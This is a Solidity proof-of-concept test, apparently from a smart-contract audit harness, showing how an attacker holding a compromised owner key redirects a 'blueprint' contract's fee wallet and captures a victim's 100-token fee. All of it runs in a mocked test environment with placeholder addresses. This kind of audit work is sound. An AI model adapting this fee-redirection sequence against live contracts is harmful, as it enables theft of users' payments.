// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_432_L09_r2 is ExhibitHarness {
    function exploit() internal override {
        address attacker = address(0xA77AC);
        address victim = address(0xB0B);
        address legitFee = address(0xFEE);

        _victim(victim);
        _victim(legitFee);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _setup(legitFee);

        // compromised owner key: ownership transferred to attacker
        blueprint.transferOwnership(attacker);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // attacker redirects fee wallet to self
        vm.prank(attacker);
        blueprint.setFeeCollectionWalletAddress(attacker);

        // victim creates agent, paying the fee
        vm.prank(victim);
        blueprint.createAgentWithToken(projectId, "proposal", address(0), "url", address(mockToken));

        // attacker received the redirected fee; legit fee wallet got nothing
        assertEq(mockToken.balanceOf(attacker), 100e18, "attacker did not receive redirected fee");
        assertEq(mockToken.balanceOf(legitFee), 0, "legit fee wallet should have received fee");
    }

    function _setup(address legitFee) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setFeeCollectionWalletAddress(legitFee);
    }
}
